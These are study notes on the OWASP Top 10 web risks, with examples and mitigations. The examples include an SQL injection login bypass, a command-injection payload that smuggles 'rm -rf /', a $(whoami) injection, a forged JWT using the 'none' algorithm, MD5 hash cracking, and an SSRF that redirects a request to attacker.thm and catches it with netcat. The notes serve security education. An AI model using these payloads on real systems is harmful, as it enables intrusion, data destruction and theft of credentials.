# 📚 **1. OWASP Top 10 Overview**

The **OWASP Top 10** represents the **most critical web application security risks**. This section will break down each topic, explaining **how vulnerabilities occur, their impact, and how they can be exploited**.

You will also apply **theory in practical challenges**.

---

## 🏛 **OWASP Top 10 Vulnerabilities**

1️⃣ **Broken Access Control**  
2️⃣ **Cryptographic Failures**  
3️⃣ **Injection**  
4️⃣ **Insecure Design**  
5️⃣ **Security Misconfiguration**  
6️⃣ **Vulnerable and Outdated Components**  
7️⃣ **Identification and Authentication Failures**  
8️⃣ **Software and Data Integrity Failures**  
9️⃣ **Security Logging & Monitoring Failures**  
🔟 **Server-Side Request Forgery (SSRF)**

---

🚀 **Next Step** → Learn about **Broken Access Control** in web applications! 🔍

---
# 📚 **2. Broken Access Control**

**Broken Access Control** occurs when a website **fails to enforce proper authorization**, allowing unauthorized users to access **restricted pages, data, or functionalities**.

✔ **Users should only access what they are permitted to.**  
✔ **If access controls fail, attackers can bypass authorization mechanisms.**

---

## 🏛 **1️⃣ What is Broken Access Control?**

Web applications often have **protected pages** accessible only to specific users (e.g., admin panels). If an unauthorized user can access these pages, it means **access control is broken**.

📌 **Potential Consequences**

- **View sensitive information** belonging to other users.
- **Access unauthorized functionality** (e.g., deleting accounts, modifying data).
- **Perform actions beyond their intended privilege level**.

---

## 🔹 **2️⃣ Real-World Example: YouTube Private Video Leak (2019)**

A vulnerability allowed attackers to **retrieve frames from private YouTube videos**.

✔ The researcher **requested individual frames** from private videos.  
✔ By sending multiple requests, they could **reconstruct the entire video**.  
✔ This **violated user expectations** since private videos were meant to be **completely inaccessible**.

📌 **Impact:**

- Attackers could **bypass authorization** and access content **meant to be private**.

---
# 📚 **3. Insecure Direct Object Reference (IDOR)**

**Insecure Direct Object Reference (IDOR)** is an **access control vulnerability** that allows attackers to access **unauthorized resources** by modifying **object identifiers** in a request.

✔ **Occurs when applications expose Direct Object References (DOR) without proper authorization checks.**  
✔ **Attackers manipulate identifiers (e.g., User IDs, Account Numbers) to access other users' data.**

---

## 🏛 **1️⃣ What is IDOR?**

IDOR occurs when an application **fails to verify user ownership** before granting access to an object.

📌 **Potential Consequences**

- **Unauthorized access** to other users' data (e.g., personal information, banking details).
- **Privilege escalation** (e.g., gaining admin access by changing a user ID).
- **Manipulation of sensitive data** (e.g., modifying orders, deleting accounts).

---

## 🔹 **2️⃣ Real-World Example: IDOR in a Banking Application**

Imagine logging into a **banking website** and being redirected to:

```plaintext
https://bank.thm/account?id=111111
```

This URL retrieves account details for **ID 111111**. However, an attacker **modifies the ID**:

```plaintext
https://bank.thm/account?id=222222
```

📌 **If the application lacks access control verification**, the attacker can: ✔ View **another user’s banking information**.  
✔ Modify **account details** without authorization.  
✔ Transfer funds from **another user's account**.

💡 **Key Issue:**

- The application **exposes a Direct Object Reference (`id=111111`)**.
- It **fails to verify whether the requesting user owns the account**.

---
# 📚 **4. Cryptographic Failures**

**Cryptographic Failure** refers to vulnerabilities arising from **misuse, weak implementation, or complete lack of cryptography** for protecting sensitive data.

✔ **Web applications rely on cryptography** to ensure **confidentiality** and **data integrity** at multiple levels.  
✔ **Failure to properly implement encryption** can lead to **data leaks, unauthorized access, and attacks like MITM (Man-in-the-Middle).**

---

## 🏛 **1️⃣ The Role of Cryptography in Web Applications**

Web applications use encryption in **two primary scenarios**:

✔ **Encryption in Transit** → Protects data while being transmitted between the **client and server**.  
✔ **Encryption at Rest** → Protects stored data on **servers and databases** from unauthorized access.

📌 **Example: Secure Email Application**

- When logging into an email service, communications should be **encrypted in transit** to prevent eavesdropping.
- Emails stored on the server should be **encrypted at rest** to prevent unauthorized access.

---

## 🔹 **2️⃣ Consequences of Cryptographic Failures**

✔ **Exposure of sensitive user data** (e.g., passwords, financial details).  
✔ **Man-in-the-Middle (MITM) attacks** due to weak or missing encryption.  
✔ **Use of outdated or weak cryptographic algorithms** (e.g., MD5, SHA-1).  
✔ **Improper key management** (e.g., hardcoded encryption keys in source code).

---

## 🔹 **3️⃣ Real-World Example: MITM Attack**

✔ An attacker **intercepts user connections** using a compromised network.  
✔ If the website **does not enforce HTTPS**, the attacker **can capture login credentials** in plaintext.  
✔ Even if encryption is present, using **weak cryptographic ciphers** makes data easier to decrypt.

💡 **Some vulnerabilities do not even require network attacks**—sensitive data may be stored **unencrypted on the web server** itself.

---
# 📚 **5. Sensitive Data Exposure via Flat-File Databases**

**Sensitive Data Exposure** occurs when an application **fails to properly protect confidential information**, such as **passwords, financial data, or personally identifiable information (PII)**.

✔ **Databases store large amounts of data for web applications.**  
✔ **Exposed databases can lead to complete data breaches.**

---

## 🏛 **1️⃣ Understanding Flat-File Databases**

✔ **Databases are usually stored on dedicated database servers** (e.g., MySQL, MariaDB).  
✔ **Flat-file databases** store data in a **single file** on the system instead of a separate database service.  
✔ **SQLite is the most common flat-file database format**, often used in small web applications.

📌 **Problem: Exposed Flat-File Databases**

- If a **flat-file database is stored in the web root directory**, an attacker **can download it**.
- Once downloaded, the database can be queried **offline**, exposing **sensitive data**.

---

## 🔹 **2️⃣ Accessing an SQLite Flat-File Database**

After successfully downloading an SQLite database file, it can be accessed using:

```bash
sqlite3 <database-name>
```

### **Viewing Tables in the Database**

```sql
.tables
```

### **Checking Table Structure**

```sql
PRAGMA table_info(customers);
```

### **Dumping All Data**

```sql
SELECT * FROM customers;
```

📌 **Example Data from an Exposed Database:**

```
0|Joy Paulson|4916 9012 2231 7905|5f4dcc3b5aa765d61d8327deb882cf99
```

✔ **custID:** `0`  
✔ **custName:** `Joy Paulson`  
✔ **creditCard:** `4916 9012 2231 7905`  
✔ **password (hashed):** `5f4dcc3b5aa765d61d8327deb882cf99`

---

## 🔹 **3️⃣ Security Risks of Exposed Databases**

✔ **Unauthorized access to sensitive data** (credit cards, passwords, emails).  
✔ **Stored passwords might be weakly hashed**, making them easy to crack.  
✔ **Data breaches can lead to financial fraud, identity theft, and account takeovers.**

---
# 📚 **6. Cracking Weak Password Hashes**

In the previous task, we queried an **SQLite database** and found **password hashes** stored for users. In this task, we will briefly cover **how to crack weak hashes** using an **online tool**.

✔ **Password hashes are often stored instead of plaintext passwords.**  
✔ **Weak hashes (like MD5) can be easily cracked using precomputed wordlists.**

---

## 🏛 **1️⃣ Cracking Password Hashes**

We will use **Crackstation**, a free online hash-cracking tool that relies on **a massive precomputed wordlist**.

📌 **Steps to Crack a Hash using Crackstation:** 1️⃣ Navigate to **[Crackstation](https://crackstation.net/)**.  
2️⃣ Copy the **MD5 hash** found in the database.  
3️⃣ Paste it into the **input field**.  
4️⃣ Solve the **CAPTCHA**.  
5️⃣ Click **"Crack Hashes"**.

---

## 🔹 **2️⃣ Example: Cracking an MD5 Hash**

✔ In the previous task, we found **Joy Paulson's hashed password**:

```plaintext
5f4dcc3b5aa765d61d8327deb882cf99
```

✔ When pasted into Crackstation, the result was:

```plaintext
password
```

✔ The password was successfully cracked because **it exists in Crackstation’s wordlist**.

---

## 🔹 **3️⃣ Limitations of Crackstation**

✔ Crackstation **uses a precomputed wordlist** to break hashes.  
✔ **If the password is complex (not in the wordlist), Crackstation cannot crack it.**  
✔ For stronger passwords, **more sophisticated tools** like **John the Ripper** or **Hashcat** are required.

---
# 📚 **7. Injection Attacks**

**Injection vulnerabilities** occur when **user-controlled input** is **interpreted as commands or parameters**, allowing an attacker to manipulate application behavior.

✔ **These flaws are common in web applications.**  
✔ **Different types of injection depend on the technologies used.**

---

## 🏛 **1️⃣ Types of Injection Attacks**

### **SQL Injection (SQLi)**

✔ Occurs when **user input is passed to SQL queries** without proper validation.  
✔ Attackers can **manipulate SQL queries** to:

- **Extract sensitive data** (e.g., credentials, PII).
- **Modify or delete database records**.
- **Bypass authentication mechanisms**.

📌 **Example of a vulnerable SQL query:**

```sql
SELECT * FROM users WHERE username = 'user' AND password = 'pass';
```

If an attacker inputs:

```plaintext
' OR '1'='1
```

The query becomes:

```sql
SELECT * FROM users WHERE username = '' OR '1'='1' AND password = '';
```

This condition always evaluates to **true**, potentially **granting unauthorized access**.

---

### **Command Injection**

✔ Occurs when **user input is passed to system commands**.  
✔ Attackers can execute **arbitrary system commands** on the server.  
✔ Can lead to **full system compromise**.

📌 **Example of a vulnerable system command:**

```python
import os
user_input = input("Enter filename: ")
os.system("cat " + user_input)
```

If an attacker inputs:

```plaintext
file.txt; rm -rf /
```

This executes:

```plaintext
cat file.txt; rm -rf /
```

Potentially **deleting system files**.

---

## 🔹 **2️⃣ Preventing Injection Attacks**

✔ **Input Validation**

- Use an **allow list** to accept only **safe** inputs or characters.
- **Reject unexpected input** before processing.

✔ **Stripping Dangerous Input**

- Remove **special characters** that can modify query behavior.

✔ **Using Secure Libraries**

- Use **prepared statements & parameterized queries** instead of **concatenation**.
- Leverage **security libraries** that sanitize input automatically.

---
# 📚 **8. Command Injection**

**Command Injection** occurs when **user input is passed directly to system commands** on a server without proper validation. This allows attackers to **execute arbitrary operating system commands**.

✔ **Affects applications that execute system commands using user-controlled input.**  
✔ **Can lead to full system compromise, privilege escalation, and lateral movement.**

---

## 🏛 **1️⃣ Understanding Command Injection**

Web applications often use **server-side functions** to execute system commands. If user input is **not sanitized**, attackers can inject **malicious commands**.

📌 **Potential Consequences**

- **Execute system commands remotely.**
- **Enumerate system users & network configurations.**
- **Modify or delete files on the server.**
- **Gain a foothold for further exploitation.**

---

## 🔹 **2️⃣ Example: Vulnerable PHP Code**

The following **PHP script** is vulnerable to command injection:

```php
<?php
    if (isset($_GET["mooing"])) {
        $mooing = $_GET["mooing"];
        $cow = 'default';

        if(isset($_GET["cow"]))
            $cow = $_GET["cow"];
        
        passthru("perl /usr/bin/cowsay -f $cow $mooing");
    }
?>
```

📌 **Why is this vulnerable?** ✔ The script **directly concatenates user input** (`$cow` and `$mooing`) into a **system command**.  
✔ The `passthru()` function **executes commands on the system** without sanitization.  
✔ Attackers can **inject additional commands** using special syntax.

---

## 🔹 **3️⃣ Exploiting Command Injection**

Linux allows **inline command execution** using **`$(command)`**.

📌 **Example of Injecting a Command** If an attacker sends the following GET request:

```plaintext
http://target.com/cowsay.php?mooing=$(whoami)
```

The command executed would be:

```bash
perl /usr/bin/cowsay -f default $(whoami)
```

✔ The **`whoami` command** executes first and replaces `$(whoami)`.  
✔ The result is displayed inside **cowsay's output**, confirming **code execution**.

---

## 🔹 **4️⃣ Useful Commands for Enumeration**

After gaining command execution, attackers can run:

```bash
whoami        # Check current user
id            # Get user ID & privileges
ifconfig      # Get network info (use `ip addr` on newer systems)
uname -a      # Get system details
ps -ef        # List running processes
```

✔ These commands help **enumerate the system** and **identify privilege escalation paths**.

---
# 📚 **9. Insecure Design**

**Insecure Design** refers to **vulnerabilities that stem from flaws in an application's architecture**, rather than poor implementation or misconfiguration.

✔ **These vulnerabilities originate during the design phase** and persist throughout development.  
✔ **Threat modeling failures** and **developer shortcuts** often lead to insecure design flaws.

---

## 🏛 **1️⃣ Understanding Insecure Design**

Unlike implementation vulnerabilities, **insecure design issues are systemic** and can be difficult to fix **without redesigning parts of the application**.

📌 **Common Causes of Insecure Design**

- **Lack of threat modeling** during planning.
- **Assumptions about user behavior** that fail under real-world attack scenarios.
- **Developer shortcuts** (e.g., **disabling security features during testing** and forgetting to re-enable them).

---

## 🔹 **2️⃣ Real-World Example: Instagram Password Reset Flaw**

✔ Instagram used a **6-digit code** for password resets, sent via SMS.  
✔ **Rate-limiting was implemented**, blocking users after **250 attempts per IP**.  
✔ **Design Flaw:** Rate-limiting was **only enforced per IP address**.

📌 **Why was this a security issue?**

- Attackers **could distribute brute-force attempts** across **thousands of IPs**.
- Using **cloud services**, attackers could **automate requests at scale**.
- **A million possible codes** required **4000 IPs** to brute-force all possibilities.

💡 **This was a fundamental design flaw**—the assumption that **attackers wouldn’t use distributed IPs** was incorrect.

---

## 🔹 **3️⃣ The Challenges of Fixing Insecure Design**

✔ **Fixing insecure design requires architectural changes**, not just code fixes.  
✔ **Rebuilding major parts of the application** is often required.

📌 **Preventing Insecure Design**

- Implement **Threat Modeling** at the early stages of development.
- Use **secure development lifecycles (SSDLC)** to mitigate design flaws before production.
- Assume **attackers will use automated tools** and **distributed infrastructure** to bypass controls.

---
# 📚 **10. Security Misconfiguration**

**Security Misconfigurations** occur when applications, servers, or frameworks **are not securely configured**, leaving them **exposed to attacks**.

✔ **Even the latest software can be vulnerable if improperly configured.**  
✔ **Misconfigurations can lead to unauthorized access, data leaks, and system compromise.**

---

## 🏛 **1️⃣ Common Types of Security Misconfigurations**

✔ **Poorly configured cloud permissions** (e.g., publicly accessible **S3 buckets**).  
✔ **Unnecessary services, pages, or accounts enabled**.  
✔ **Default credentials left unchanged** (e.g., `admin:admin`).  
✔ **Overly detailed error messages** exposing system information.  
✔ **Lack of security headers** (e.g., missing `Content-Security-Policy`).

📌 **Why is this dangerous?**

- Misconfigurations **often lead to other vulnerabilities** (e.g., command injection, XXE).
- Attackers **scan for default configurations** in widely used applications.

---

## 🔹 **2️⃣ Debugging Interfaces: A High-Risk Misconfiguration**

Debugging interfaces are **intended for development** but can be **left enabled in production**, creating a **major security risk**.

📌 **Real-World Example: Patreon Hack (2015)** ✔ A security researcher found an **open debug interface** for the **Werkzeug console**.  
✔ **Werkzeug** is a Python framework that **executes code on the server**.  
✔ Attackers exploited this to **run arbitrary Python commands**, leading to a **massive data breach**.

💡 **Lesson:** Debugging interfaces **must be disabled in production environments** to prevent **remote code execution (RCE) risks**.

---
# 📚 **11. Identification and Authentication Failures**

**Authentication and session management** are core components of web applications, ensuring that only **authorized users** can access specific resources.

✔ **Authentication verifies user identity before granting access.**  
✔ **Session management maintains user state across HTTP(S) requests.**  
✔ **Flaws in authentication mechanisms can lead to unauthorized access.**

---

## 🏛 **1️⃣ Common Authentication Vulnerabilities**

✔ **Brute Force Attacks:**

- Attackers repeatedly attempt usernames and passwords until they succeed.
- Applications without rate limiting or lockout mechanisms are vulnerable.

✔ **Weak Credentials:**

- Allowing users to set **weak passwords** (e.g., `password1`, `123456`).
- Attackers can **easily guess or dictionary-attack these credentials**.

✔ **Weak Session Cookies:**

- Session cookies **identify and authenticate users** after login.
- If cookies are **predictable or poorly generated**, attackers can **spoof sessions** and take over accounts.

---

## 🔹 **2️⃣ Mitigating Authentication Flaws**

✔ **Enforce Strong Password Policies**

- Require **complex passwords** (uppercase, lowercase, numbers, special characters).
- **Prevent common passwords** using blocklists (e.g., `password1`, `qwerty`).

✔ **Prevent Brute Force Attacks**

- Implement **account lockouts** after multiple failed attempts.
- Use **progressive delays** to slow down brute-force attacks.

✔ **Implement Multi-Factor Authentication (MFA)**

- Require **an additional authentication step** (e.g., OTP via SMS/email, hardware token).
- Even if attackers guess a password, they still need **a second authentication factor**.

---

## 🔹 **3️⃣ Real-World Example: Username Re-Registration Flaw**

📌 **Scenario:**  
✔ A developer **forgets to sanitize usernames** during registration.  
✔ The system allows **creating an account with a slight variation** of an existing username.  
✔ This **grants access to the original user’s data**.

📌 **Exploiting the Flaw:**

1. An attacker **tries to re-register** an existing username with **a leading space**:
    
    ```plaintext
    " admin" (instead of "admin")
    ```
    
2. The application **fails to detect the duplicate** and **registers the new user**.
3. The attacker **now has access** to the admin’s data or privileges.

💡 **Lesson:**  
✔ **Username validation must strip spaces, special characters, and duplicates.**  
✔ **Ensure proper sanitization of user input to prevent registration flaws.**

---
# 📚 **12. Software and Data Integrity Failures**

**Software and Data Integrity Failures** occur when applications **fail to verify the integrity of software, libraries, or data**, allowing attackers to modify or inject malicious content.

✔ **Integrity ensures that data remains unmodified and trustworthy.**  
✔ **Failure to enforce integrity checks can lead to unauthorized data modifications, attacks, or system compromises.**

---

## 🏛 **1️⃣ Understanding Integrity**

✔ **Integrity in cybersecurity** means ensuring that data has **not been tampered with**.  
✔ **Hashing algorithms** (e.g., MD5, SHA-256) allow users to verify that **files and data remain unaltered**.

📌 **Example: File Integrity Verification**

- When downloading software, a **hash checksum** is often provided.
- Users can **compare the file’s hash** with the published hash to verify it **hasn’t been altered**.
- If the hashes match, the file is **authentic and unchanged**.

---

## 🔹 **2️⃣ Software Integrity Failures**

✔ Occurs when **applications load external code or libraries without verifying their integrity**.  
✔ Attackers can **modify or replace libraries** to inject **malicious code**.

📌 **Example: jQuery Library Tampering**  
✔ Websites often **load JavaScript libraries from external sources** (e.g., `code.jquery.com`).  
✔ If an attacker **compromises the external source**, they can modify the script to **execute malicious code** on all users' browsers.

✔ **Mitigation: Use Subresource Integrity (SRI)**

- Websites should include a **hash checksum** of external resources.
- If the file **doesn’t match the expected hash**, the browser **rejects it**.

```html
<script src="https://code.jquery.com/jquery-3.6.1.min.js" 
        integrity="sha256-o88AwQnZB+VDvE9tvIXrMQaPlFFSUTR+nldQm1LuPXQ=" 
        crossorigin="anonymous"></script>
```

---

## 🔹 **3️⃣ Data Integrity Failures**

✔ Occurs when **applications trust user-modifiable data** without validation.  
✔ Attackers can **alter stored data** to escalate privileges or modify application behavior.

📌 **Example: Manipulating Cookies for Authentication**  
✔ Web applications use **cookies** to track logged-in users.  
✔ If a session cookie stores **plaintext usernames**, an attacker can **modify it to impersonate other users**.

✔ **Mitigation: Use JSON Web Tokens (JWT) with Signatures**

- JWTs provide **integrity verification** using cryptographic signatures.
- If a user **modifies the token**, the signature **no longer matches**, and authentication fails.

---

## 🔹 **4️⃣ JWT "None Algorithm" Vulnerability**

✔ Some JWT implementations previously **allowed the "none" algorithm**, meaning **no signature verification was performed**.  
✔ Attackers could **modify the JWT payload**, change the `alg` field to `"none"`, and **remove the signature**, bypassing authentication.

📌 **Example: Exploiting the None Algorithm**

1. **Original JWT:**
    
    ```
    eyJ0eXAiOiJKV1QiLCJhbGciOiJIUzI1NiJ9.eyJ1c2VybmFtZSI6Imd1ZXN0IiwiZXhwIjoxNjY1MDc2ODM2fQ.C8Z3gJ7wPgVLvEUonaieJWBJBYt5xOph2CpIhlxqdUw
    ```
    
2. **Modified JWT (Removing Signature & Setting `alg: none`)**
    
    ```
    eyJ0eXAiOiJKV1QiLCJhbGciOiJub25lIn0.eyJ1c2VybmFtZSI6ImFkbWluIn0.
    ```
    

✔ **Without proper validation, the application accepts the modified token** and **grants admin access**.

---
# 📚 **13. Security Logging & Monitoring Failures**

**Security logging and monitoring failures** occur when web applications **fail to properly log and detect suspicious activities**, preventing effective incident response.

✔ **Logs help trace attackers' actions and determine the risk & impact of incidents.**  
✔ **Without proper monitoring, attackers can remain undetected and escalate their attacks.**

---

## 🏛 **1️⃣ Importance of Logging & Monitoring**

✔ **Logging ensures there is a record of user actions**, helping investigators track security incidents.  
✔ **Without logging, attackers can operate unnoticed**, increasing the **risk of prolonged attacks**.

📌 **Consequences of Poor Logging & Monitoring**

- **Regulatory damage:** If sensitive data is stolen **without logs to track the breach**, companies may **face fines** under regulations like **GDPR**.
- **Increased attack surface:** If an attacker gains access and **no logs track their actions**, they can **further escalate their attacks** unnoticed.

---

## 🔹 **2️⃣ Essential Information to Log**

✔ **HTTP status codes** (e.g., `200 OK`, `403 Forbidden`, `500 Internal Server Error`).  
✔ **Time Stamps** to track when an event occurred.  
✔ **Usernames** to identify which account was involved.  
✔ **API endpoints/page locations** accessed.  
✔ **IP addresses** of users for forensic analysis.

📌 **Logs must be stored securely** and **multiple copies should be kept in different locations** to prevent attackers from modifying or deleting them.

---

## 🔹 **3️⃣ Suspicious Activity Detection**

✔ **Multiple failed authentication attempts** → Could indicate a brute-force attack.  
✔ **Requests from unusual IPs or locations** → Could indicate account takeover attempts.  
✔ **Use of automated tools** → Identified through **User-Agent headers** or **rapid request patterns**.  
✔ **Common attack payloads** → Detecting payloads used in **SQLi, XSS, and LFI** can indicate malicious activity.

---

## 🔹 **4️⃣ Rating & Responding to Security Events**

✔ **Not all suspicious activity is equally critical.**  
✔ **Higher-impact actions (e.g., privilege escalation, data exfiltration) require urgent response.**  
✔ **Alerts should be triggered for critical threats**, ensuring **rapid incident response**.

---
# 📚 **14. Server-Side Request Forgery (SSRF)**

**Server-Side Request Forgery (SSRF)** occurs when an attacker can **trick a web application into making unintended requests** to arbitrary destinations **on their behalf**.

✔ **Attackers manipulate web requests to target internal or external systems.**  
✔ **SSRF is often found in applications interacting with third-party services.**  

---

## 🏛 **1️⃣ Understanding SSRF**
SSRF vulnerabilities typically arise when **a web application allows users to specify URLs for outgoing requests** without proper validation.

📌 **Example: Exploiting an SMS Notification API**
✔ A web application **sends SMS messages** via an external provider.  
✔ The API requires an **authentication key** for billing purposes.  
✔ The **server name is exposed in the request**, allowing an attacker to modify it.  

📌 **Exploitation**
The attacker changes the server parameter to **redirect the request to a controlled server**:

```plaintext
https://www.mysite.com/sms?server=attacker.thm&msg=ABC
```

This makes the vulnerable application send a request to:

```plaintext
https://attacker.thm/api/send?msg=ABC
```

✔ The attacker **intercepts the request** using **Netcat**:

```bash
user@attackbox$ nc -lvp 80
Listening on 0.0.0.0 80
Connection received on 10.10.1.236 43830
GET /:8087/public-docs/123.pdf HTTP/1.1
Host: 10.10.10.11
User-Agent: PycURL/7.45.1 libcurl/7.83.1 OpenSSL/1.1.1q zlib/1.2.12 brotli/1.0.9 nghttp2/1.47.0
Accept: */*
```

✔ The attacker **captures API keys** or other sensitive data from the forwarded request.  

---

## 🔹 **2️⃣ SSRF Exploitation Scenarios**
✔ **Internal Network Enumeration**  
  - Attackers **scan internal services** by sending requests to **internal IPs**.  
✔ **Bypassing Access Controls**  
  - Some services **trust internal requests**, allowing attackers to access **restricted endpoints**.  
✔ **Remote Code Execution (RCE) via Non-HTTP Services**  
  - SSRF can sometimes be used to interact with **exposed internal services**, potentially leading to **RCE**.  

📌 **Example: Abusing Trust Relationships**
✔ Many cloud environments **allow internal services to communicate without authentication**.  
✔ An attacker can **send requests to internal metadata services**, retrieving **sensitive credentials** or configuration data.  